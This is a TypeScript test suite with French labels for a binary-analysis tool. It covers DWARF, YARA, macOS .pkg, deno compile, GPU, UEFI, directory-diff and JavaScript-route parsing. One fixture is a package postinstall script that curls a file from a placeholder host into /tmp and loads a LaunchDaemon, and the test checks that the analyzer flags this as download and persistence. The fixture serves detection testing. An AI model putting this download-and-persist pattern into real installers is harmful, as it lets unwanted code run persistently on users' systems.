test('DWARF : nom du fichier .dwo d’une unité squelette (DW_AT_GNU_dwo_name)', async () => {
  const abbrev = cat([1, 0x11, 0], [0x03, 0x08], [0x25, 0x08], [0xb0, 0x42, 0x08], [0x13, 0x0b], [0, 0], [0]);
  const die = cat([1], 'a.c', [0], 'clang', [0], 'a.dwo', [0], [0x0c], [0]);
  const info = cat(u32(2 + 4 + 1 + die.length), u16(4), u32(0), [4], die);
  const f = put('dwarf/split.elf', elf32([{ name: '.text', addr: 0x1000, data: Buffer.from([0xc3]), x: true }, { name: '.debug_abbrev', addr: 0x2000, data: abbrev }, { name: '.debug_info', addr: 0x3000, data: info }], { syms: { main: 0x1000 } }));
  const u = await data('dwarf', { target: f, view: 'units' });
  assert.equal(u[0].fichier, 'a.c'); assert.equal(u[0].dwo, 'a.dwo');
  const o = await data('dwarf', { target: f });
  assert.deepEqual(o.fichiers_dwo, ['a.dwo']);
});

// ---------- YARA : rien n'est écarté en silence ----------
test('yara : étiquettes, métadonnées, toutes les correspondances comptées, empreinte des règles', async () => {
  const { createHash } = await import('node:crypto');
  const rule = 'rule marque : essai { meta: auteur = "revelix" strings: $a = "MARQUE" condition: $a }';
  const f = put('yara/t.bin', Buffer.from('xx MARQUE '.repeat(300)));
  const [h] = await data('yara', { target: f, rules: rule });
  assert.equal(h.regle, 'marque'); assert.deepEqual(h.etiquettes, ['essai']); assert.match(JSON.stringify(h.meta), /revelix/);
  assert.equal(h.correspondances, 300); assert.equal(h.motifs.length, 200); assert.equal(h.non_montrees, 100); assert.equal(h.motifs[1].decalage, '0xd');
  assert.equal(h.sha256_regles, createHash('sha256').update(rule).digest('hex'));
});

// ---------- Paquet d'installation macOS ----------
const NUL = String.fromCharCode(0);
const cpioEntry = (n: string, d: Buffer, mode = 0o100644) => { const p4 = (b: Buffer) => Buffer.concat([b, Buffer.alloc((4 - (b.length % 4)) % 4)]); return p4(Buffer.concat([p4(Buffer.from('070701' + [1, mode, 0, 0, 1, 0, d.length, 0, 0, 0, 0, n.length + 1, 0].map((v) => v.toString(16).padStart(8, '0')).join('') + n + NUL, 'latin1')), d])); };
const cpioOf = (files: [string, string, number?][]) => Buffer.concat([...files.map(([n, d, m]) => cpioEntry(n, Buffer.from(d), m)), cpioEntry('TRAILER!!!', Buffer.alloc(0))]);
async function xarPkg(files: { name: string; data: Buffer }[]): Promise<Buffer> {
  const { createHash } = await import('node:crypto');
  const heap: Buffer[] = [Buffer.alloc(20)], fx: string[] = [];
  let off = 20;
  files.forEach((f, i) => { fx.push(`<file id="${i + 2}"><name>${f.name}</name><type>file</type><data><offset>${off}</offset><size>${f.data.length}</size><length>${f.data.length}</length><encoding style="application/octet-stream"/></data></file>`); heap.push(f.data); off += f.data.length; });
  const toc = `<?xml version="1.0" encoding="UTF-8"?><xar><toc><checksum style="sha1"><offset>0</offset><size>20</size></checksum>${fx.join('')}</toc></xar>`, tz = deflateSync(Buffer.from(toc));
  heap[0] = createHash('sha1').update(tz).digest();
  const h = Buffer.alloc(28); h.write('xar!', 0, 'latin1'); h.writeUInt16BE(28, 4); h.writeUInt16BE(1, 6); h.writeBigUInt64BE(BigInt(tz.length), 8); h.writeBigUInt64BE(BigInt(toc.length), 16); h.writeUInt32BE(1, 24);
  return Buffer.concat([h, tz, ...heap]);
}
test('paquet macOS (.pkg) : composant, script post-installation et ses gestes, contenu, empreinte de la table xar', async () => {
  const { gzipSync } = await import('node:zlib');
  const info = '<pkg-info identifier="org.revelix.essai" version="1.0" install-location="/" auth="root"><scripts><postinstall file="./postinstall"/></scripts></pkg-info>';
  const script = '#!/bin/sh' + String.fromCharCode(10) + 'curl -o /tmp/x https://example.test/x && launchctl load /Library/LaunchDaemons/x.plist';
  const pkg = await xarPkg([{ name: 'PackageInfo', data: Buffer.from(info) }, { name: 'Scripts', data: gzipSync(cpioOf([['postinstall', script, 0o100755]])) }, { name: 'Payload', data: gzipSync(cpioOf([['usr/local/bin/outil', 'binaire', 0o100755], ['usr/local/share/a.txt', 'texte']])) }, { name: 'Bom', data: Buffer.from('BOMStore') }]);
  const r = await data('package', { target: put('pkg/essai.pkg', pkg) });
  const c = r.composants[0];
  assert.equal(c.identifiant, 'org.revelix.essai'); assert.equal(c.droits, 'root'); assert.deepEqual(c.scripts_declares, ['postinstall ./postinstall']);
  assert.equal(c.scripts[0].interpreteur, '/bin/sh'); assert.deepEqual(c.scripts[0].a_examiner, ['téléchargement', 'service launchd chargé', 'persistance launchd', 'fichiers temporaires']);
  assert.equal(c.contenu.fichiers, 2); assert.equal(c.contenu.executables, 1); assert.equal(c.nomenclature, 'présente');
  assert.equal(r.signature.empreinte_table.accord, true); assert.match(r.signature.signature, /non signé/);
  // Empreinte de la table altérée : dite
  const bad = Buffer.from(pkg); const hs = 28 + Number(bad.readBigUInt64BE(8)); bad[hs] ^= 0xff;
  const rb = await data('package', { target: put('pkg/altere.pkg', bad) });
  assert.equal(rb.signature.empreinte_table.accord, false); assert.ok(rb.remarques.some((x: string) => /modifié ou abîmé/.test(x)));
});

// ---------- deno compile ----------
test('deno compile : métadonnées, permissions, module distant transpilé, système de fichiers virtuel, extraction', async () => {
  const { elf64 } = await import('./helpers.ts');
  const meta = Buffer.from(JSON.stringify({ argv: ['--port', '8080'], entrypoint_key: 'file:///app/main.ts', v8_flags: ['--max-old-space-size=512'], permissions: { allow_net: ['example.test'], allow_read: [], allow_env: null, no_prompt: true }, env_vars_from_env_file: { API_KEY: 'x' }, unstable_config: { features: [] }, app_name: 'essai', vfs_case_sensitivity: 's' }));
  const spec = Buffer.from('https://deno.land/std/fmt.ts'), src = Buffer.from('export const a = 1;'), tr = Buffer.from('const a=1');
  const vfs = Buffer.from(JSON.stringify([{ Dir: { n: 'app', e: [{ File: { n: 'main.ts', o: [0, 10], m: [10, 5], x: true } }, { Symlink: { n: 'lien', p: ['app', 'main.ts'] } }] } }]));
  const body = cat('d3n0l4nd', u64(meta.length), meta, u64(0), u32(1), u32(spec.length), spec, u32(0), u32(0), u32(1), u32(0), [4], u32(src.length), src, [1], u32(tr.length), tr, u64(vfs.length), vfs, u64(15), 'console.lo', 'g(1)', [0x3b], 'd3n0l4nd');
  const exe = cat(elf64(62, Buffer.from([0xc3]), { syms: { main: 0 } }), body);
  const f = put('deno/app', exe), r = await data('decode', { target: f });
  assert.equal(r.format, 'exécutable deno compile'); assert.equal(r.point_d_entree, 'file:///app/main.ts'); assert.equal(r.couverture, 'complète');
  assert.deepEqual(r.permissions, ['net (example.test)', 'read (tout)']); assert.equal(r.sans_demande, true); assert.deepEqual(r.variables_d_environnement.noms, ['API_KEY']);
  assert.equal(r.modules_distants.nombre, 1); assert.equal(r.modules_distants.liste[0].type, 'TypeScript');
  assert.deepEqual(r.systeme_de_fichiers, { fichiers: 1, dossiers: 1, liens: 1, octets: 15 });
  const l = await data('unpack', { target: f, action: 'list' });
  const paths = l.map((e: any) => e.chemin);
  for (const p of ['deno/metadata.json', 'deno-remote/deno.land/std/fmt.ts', 'deno-remote/deno.land/std/fmt.ts.deno-transpile.js', 'deno-vfs/app/main.ts', 'deno-vfs/app/main.ts.deno-transpile.js']) assert.ok(paths.includes(p), p);
  const t = await call('unpack', { target: f, action: 'read', path: 'deno-vfs/app/main.ts' });
  assert.match(t.text, /console\.lo/);
  // Section abîmée : lecture arrêtée, dite
  const cut2 = exe.subarray(0, exe.length - 40), rc = await data('decode', { target: put('deno/abime', cut2) });
  assert.equal(rc.couverture, 'partielle'); assert.ok(rc.anomalies.some((a: string) => /lecture arrêtée/.test(a)));
});

// ---------- Objets de code GPU ----------
/** MessagePack minimal (cartes, tableaux, chaînes, entiers positifs, booléens) pour les essais. */
function mp(v: any): Buffer {
  if (typeof v === 'boolean') return Buffer.from([v ? 0xc3 : 0xc2]);
  if (typeof v === 'number') return v < 128 ? Buffer.from([v]) : v < 65536 ? cat([0xcd], u16b(v)) : cat([0xce], u32b(v));
  if (typeof v === 'string') { const s = Buffer.from(v); return s.length < 32 ? cat([0xa0 | s.length], s) : cat([0xd9, s.length], s); }
  if (Array.isArray(v)) return cat([0x90 | v.length], ...v.map(mp));
  const e = Object.entries(v);
  return cat(e.length < 16 ? [0x80 | e.length] : [0xde, 0, e.length], ...e.flatMap(([k, x]) => [mp(k), mp(x)]));
}
test('GPU : objet de code AMD (gfx906, xnack, sramecc, noyaux décrits par la note MessagePack) et fatbin CUDA (PTX en clair et LZ4)', async () => {
  const meta = mp({ 'amdhsa.version': [1, 2], 'amdhsa.target': 'amdgcn-amd-amdhsa--gfx906:sramecc-:xnack+', 'amdhsa.kernels': [{ '.name': 'saxpy', '.symbol': 'saxpy.kd', '.args': [{ '.name': 'x', '.size': 8, '.value_kind': 'global_buffer', '.address_space': 'global' }, { '.name': 'a', '.size': 4, '.value_kind': 'by_value' }], '.group_segment_fixed_size': 0, '.private_segment_fixed_size': 0, '.kernarg_segment_size': 12, '.max_flat_workgroup_size': 256, '.sgpr_count': 10, '.vgpr_count': 4, '.wavefront_size': 64 }] });
  const note = cat(u32(7), u32(meta.length), u32(32), 'AMDGPU', [0, 0], meta, Buffer.alloc((4 - (meta.length % 4)) % 4));
  const eh = Buffer.alloc(64); Buffer.from([0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 64, 2]).copy(eh);
  eh.writeUInt16LE(3, 16); eh.writeUInt16LE(224, 18); eh.writeUInt32LE(1, 20); eh.writeBigUInt64LE(64n, 32); eh.writeUInt32LE(0x2f | 0x300 | 0x800, 48); eh.writeUInt16LE(64, 52); eh.writeUInt16LE(56, 54); eh.writeUInt16LE(1, 56); eh.writeUInt16LE(64, 58);
  const ph = Buffer.alloc(56); ph.writeUInt32LE(4, 0); ph.writeBigUInt64LE(120n, 8); ph.writeBigUInt64LE(BigInt(note.length), 32); ph.writeBigUInt64LE(BigInt(note.length), 40); ph.writeBigUInt64LE(4n, 48);
  const g = await data('gpu', { target: put('gpu/k.hsaco', cat(eh, ph, note)) });
  const info = g.info ?? g;
  assert.equal(info.processeur, 'gfx906'); assert.equal(info.version_objet, 4); assert.match(info.xnack, /^activée/); assert.match(info.sramecc, /^désactivée/);
  assert.equal(info.cible, 'amdgcn-amd-amdhsa--gfx906:sramecc-:xnack+');
  assert.equal(info.noyaux[0].nom, 'saxpy'); assert.equal(info.noyaux[0].vgpr, 4); assert.deepEqual(info.noyaux[0].arguments, ['x [global_buffer, global, 8 o]', 'a [by_value, 4 o]']);
  // Fatbin : une entrée PTX en clair, une PTX compressée en un bloc LZ4 (littéraux seuls)
  const ptx = Buffer.from('.version 8.0' + String.fromCharCode(10) + '.target sm_86' + String.fromCharCode(10) + '.visible .entry addk(' + String.fromCharCode(10) + ')' + String.fromCharCode(10) + '{ ret; }');
  const lz = (x: Buffer) => { const n = x.length; const ext: number[] = []; if (n >= 15) { let r = n - 15; while (r >= 255) { ext.push(255); r -= 255; } ext.push(r); } return cat([Math.min(n, 15) << 4], ext, x); };
  const entry = (kind: number, payload: Buffer, arch: number, flags: number, csz = 0, dsz = 0) => { const h = Buffer.alloc(64); h.writeUInt16LE(kind, 0); h.writeUInt32LE(64, 4); h.writeBigUInt64LE(BigInt(payload.length), 8); h.writeUInt32LE(csz, 16); h.writeUInt32LE(arch, 28); h.writeBigUInt64LE(BigInt(flags), 40); h.writeBigUInt64LE(BigInt(dsz), 56); return cat(h, payload); };
  const c = lz(ptx), body = cat(entry(1, ptx, 86, 1), entry(1, c, 75, 1 | 0x2000, c.length, ptx.length));
  const fb = cat(u32(0xba55ed50), u16(1), u16(16), u64(body.length), body);
  const host = cat(Buffer.from('padding-avant-le-fatbin'), Buffer.alloc(9), fb);
  const r = await data('gpu', { target: put('gpu/host.bin', host) });
  const rows = (r.info ?? r).cuda;
  assert.equal(rows.length, 2); assert.deepEqual(rows[0].noyaux, ['addk']); assert.equal(rows[0].cible, 'sm_86');
  assert.equal(rows[1].codec, 'LZ4 (blocs bruts)'); assert.deepEqual(rows[1].noyaux, ['addk']); assert.equal(rows[1].architecture, 'sm_75');
});
test('GPU : lot HIP compressé CCOB v2 (zlib) : MD5 tronqué vérifié, cibles du lot', async () => {
  const { createHash } = await import('node:crypto');
  const triple = 'hipv4-amdgcn-amd-amdhsa--gfx1030', code = Buffer.from('code-objet');
  const bundle = cat('__CLANG_OFFLOAD_BUNDLE__', u64(1), u64(24 + 8 + 24 + triple.length), u64(code.length), u64(triple.length), triple, code);
  const z = deflateSync(bundle), md5 = createHash('md5').update(bundle).digest().subarray(0, 8);
  const ccob = cat('CCOB', u16(2), u16(0), u32(24 + z.length), u32(bundle.length), md5, z);
  const r = await data('gpu', { target: put('gpu/hip.bin', cat(Buffer.from('hote '), ccob)) });
  const c = (r.info ?? r).lots_compresses[0];
  assert.equal(c.version, 2); assert.equal(c.methode, 'zlib'); assert.equal(c.md5, 'accord'); assert.deepEqual(c.cibles, [triple]);
});

// ---------- UEFI : magasin de variables EDK2 et démarrage sécurisé ----------
const g2b = (g: string) => { const h = g.replace(/-/g, ''), b = Buffer.from(h, 'hex'); b.subarray(0, 4).reverse(); b.subarray(4, 6).reverse(); b.subarray(6, 8).reverse(); return b; };
test('uefi : magasin VSS authentifié (états des variables) et démarrage sécurisé (SecureBoot, SetupMode, db, dbx)', async () => {
  const GLOBAL = '8BE4DF61-93CA-11D2-AA0D-00E098032B8C', DB = 'D719B2CB-3D3A-4596-A3BC-DAD00E67656F', SHA256 = 'C1C41626-504C-4092-ACA9-41F936934328';
  const sigList = (hashes: Buffer[]) => cat(g2b(SHA256), u32(28 + hashes.length * 48), u32(0), u32(48), ...hashes.map((h) => cat(g2b('77FA9ABD-0359-4D32-BD60-28F4E78F784B'), h)));
  const v = (name: string, g: string, d: Buffer, state = 0x3f) => { const n = Buffer.from(name + String.fromCharCode(0), 'utf16le'), h = cat(u16(0x55aa), [state, 0], u32(0x27), u64(0), Buffer.alloc(16), u32(0), u32(n.length), u32(d.length), g2b(g)); const r = cat(h, n, d); return cat(r, Buffer.alloc((4 - (r.length % 4)) % 4)); };
  const vars = cat(v('SecureBoot', GLOBAL, Buffer.from([1])), v('SetupMode', GLOBAL, Buffer.from([0])), v('db', DB, sigList([Buffer.alloc(32, 1)])), v('dbx', DB, sigList([Buffer.alloc(32, 2), Buffer.alloc(32, 3)])), v('Ancienne', GLOBAL, Buffer.from('x'), 0x3c));
  const store = cat(g2b('AAF32C78-947B-439A-A180-2E144EC37792'), u32(28 + vars.length + 64), [0x5a, 0xfe], u16(0), u32(0), vars, Buffer.alloc(64, 0xff));
  const fvLen = 72 + store.length, fv = Buffer.alloc(fvLen);
  g2b('FFF12B8D-7696-4C8B-A985-2747075B4F50').copy(fv, 16); fv.writeBigUInt64LE(BigInt(fvLen), 32); fv.write('_FVH', 40, 'latin1'); fv.writeUInt16LE(72, 48); fv[55] = 2; fv.writeUInt32LE(1, 56); fv.writeUInt32LE(fvLen, 60); store.copy(fv, 72);
  const r = await data('uefi', { target: put('uefi/nvram.fv', fv) });
  assert.equal(r.variables.total, 5); assert.equal(r.variables.valide, 4); assert.equal(r.variables['supprimée'], 1);
  assert.deepEqual(r.magasins[0], { position: '0x0', taille: 28 + vars.length + 64, authentifie: true, format: 'formaté', etat: 'sain' });
  assert.equal(r.demarrage_securise.SecureBoot, 'oui'); assert.equal(r.demarrage_securise.SetupMode, 'non');
  assert.deepEqual(r.demarrage_securise.dbx, [{ type: 'SHA-256', entrees: 2, empreintes: ['02'.repeat(32), '03'.repeat(32)] }]);
  assert.equal(r.demarrage_securise.db[0].entrees, 1);
});

// ---------- Comparaison de dossiers ----------
test('diff : deux dossiers (empreinte d’arborescence, modifiés, ajoutés, retirés, déplacés)', async () => {
  const { mkdirSync, writeFileSync } = await import('node:fs'), { join } = await import('node:path'), { home } = await import('./helpers.ts');
  const A = join(home, 'arbreA'), B = join(home, 'arbreB');
  for (const [d, files] of [[A, { 'a.txt': 'un', 'b/c.bin': 'deux', 'vieux.txt': 'contenu deplace', 'retire.txt': 'x' }], [B, { 'a.txt': 'un', 'b/c.bin': 'deux modifie', 'neuf/ici.txt': 'contenu deplace', 'ajoute.txt': 'y' }]] as const) for (const [p, t] of Object.entries(files)) { mkdirSync(join(d, p, '..'), { recursive: true }); writeFileSync(join(d, p), t); }
  const r = await data('diff', { path: A, other_path: B });
  assert.equal(r.resultat, 'arborescences différentes');
  assert.deepEqual(r.nombres, { avant: 4, apres: 4, identiques: 1, modifies: 1, ajoutes: 1, retires: 1, deplaces: 1, droits_changes: 0, liens_changes: 0 });
  assert.equal(r.modifies[0].chemin, 'b/c.bin'); assert.deepEqual(r.ajoutes, ['ajoute.txt']); assert.deepEqual(r.retires, ['retire.txt']); assert.deepEqual(r.deplaces, [{ avant: 'vieux.txt', apres: 'neuf/ici.txt' }]);
  const same = await data('diff', { path: A, other_path: A });
  assert.equal(same.resultat, 'arborescences identiques'); assert.equal(same.empreinte_arborescence.avant, same.empreinte_arborescence.apres);
});

// ---------- Routes JavaScript ----------
test('js view=routes : Expo Router (groupes, paramètres, API, introuvable), React Router, Next.js, serveur HTTP', async () => {
  const expo = 'var ctx={"./_layout.tsx":a,"./(tabs)/_layout.tsx":b,"./(tabs)/index.tsx":c,"./(tabs)/settings.tsx":d,"./user/[id].tsx":e,"./docs/[...slug].tsx":f,"./api/hello+api.ts":g,"./+not-found.tsx":h};require("expo-router");';
  const r = await data('js', { target: put('js/expo.bundle.js', expo), view: 'routes' });
  const m = Object.fromEntries(r.map((x: any) => [x.fichier, `${x.route} ${x.genre}`]));
  assert.equal(m['app/(tabs)/index.tsx'], '/ écran'); assert.equal(m['app/(tabs)/settings.tsx'], '/settings écran'); assert.equal(m['app/user/[id].tsx'], '/user/:id écran');
  assert.equal(m['app/docs/[...slug].tsx'], '/docs/*slug écran'); assert.equal(m['app/api/hello+api.ts'], '/api/hello route d’API'); assert.equal(m['app/+not-found.tsx'], '/* page introuvable');
  const web = 'const routes=[{path:"/",element:h(Home)},{path:"/users/:id",element:h(User)}];app.get("/api/items",list);router.post("/api/items",create);self.__BUILD_MANIFEST={"/":["a.js"],"/blog/[slug]":["b.js"],"/_app":["c.js"]};self.__BUILD_MANIFEST_CB&&self.__BUILD_MANIFEST_CB();';
  const w = await data('js', { target: put('js/web.js', web), view: 'routes' });
  const k = w.map((x: any) => `${x.source} ${x.methode ?? ''} ${x.route}`.replace(/\s+/g, ' '));
  for (const e of ['React Router /', 'React Router /users/:id', 'serveur HTTP GET /api/items', 'serveur HTTP POST /api/items', 'Next.js /', 'Next.js /blog/:slug']) assert.ok(k.includes(e), e);
  assert.ok(!k.includes('Next.js /_app'));
});
